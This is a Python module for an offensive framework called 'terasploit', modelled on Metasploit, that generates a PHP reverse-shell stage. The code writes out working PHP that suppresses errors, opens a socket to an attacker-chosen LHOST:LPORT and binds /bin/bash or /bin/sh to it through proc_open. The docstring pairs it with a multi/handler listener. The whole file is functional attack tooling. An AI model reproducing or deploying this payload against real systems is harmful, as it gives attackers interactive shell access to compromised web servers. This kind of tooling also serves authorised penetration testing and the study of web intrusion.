from collections.abc import Sequence

from libs.arch import ARCH_PHP
from libs.platform import PLATFORM_PHP
from terasploit.module.payload import STAGE, Payload


class TerasploitModule(Payload):
    """PHP spawn stage — attempt reverse TCP shell back to LHOST:LPORT."""

    NAME: str = "PHP Spawn Stage"
    DESCRIPTION: str = (
        "One-shot stage that attempts to spawn a reverse TCP shell back to "
        "LHOST:LPORT. Tries /bin/bash then /bin/sh. The HTTP response body "
        "reports success or failure; the reverse shell session is handled by "
        "a separate TCP listener. Run exploit/multi/handler in the background."
    )
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = STAGE
    ARCH: Sequence = [ARCH_PHP]
    PLATFORM: Sequence = [PLATFORM_PHP]

    def generate_stage(self, ctx) -> bytes:
        """Return raw PHP reverse-TCP spawn stage bytes."""
        lhost = ctx.get_option("LHOST") or ""
        lport = ctx.get_option("LPORT") or "4444"
        lhost_escaped = lhost.replace("'", "\\'")
        lines = [
            "error_reporting(0);",
            f"$host = '{lhost_escaped}';",
            f"$port = {lport};",
            "$sock = @fsockopen($host, $port, $errno, $errstr, 10);",
            "if (!$sock) {",
            "    echo '[spawn_error] ' . $errstr;",
            "    exit;",
            "}",
            # Try bash first, fall back to sh.
            "$shell = file_exists('/bin/bash') ? '/bin/bash' : '/bin/sh';",
            "$proc = @proc_open(",
            "    $shell,",
            "    [0 => $sock, 1 => $sock, 2 => $sock],",
            "    $pipes",
            ");",
            "if (!$proc) {",
            "    fclose($sock);",
            "    echo '[spawn_error] proc_open failed';",
            "    exit;",
            "}",
            "echo '[spawn_ok] reverse shell spawned to ' . $host . ':' . $port;",
            "proc_close($proc);",
            "fclose($sock);",
        ]
        return "\n".join(lines).encode("utf-8")
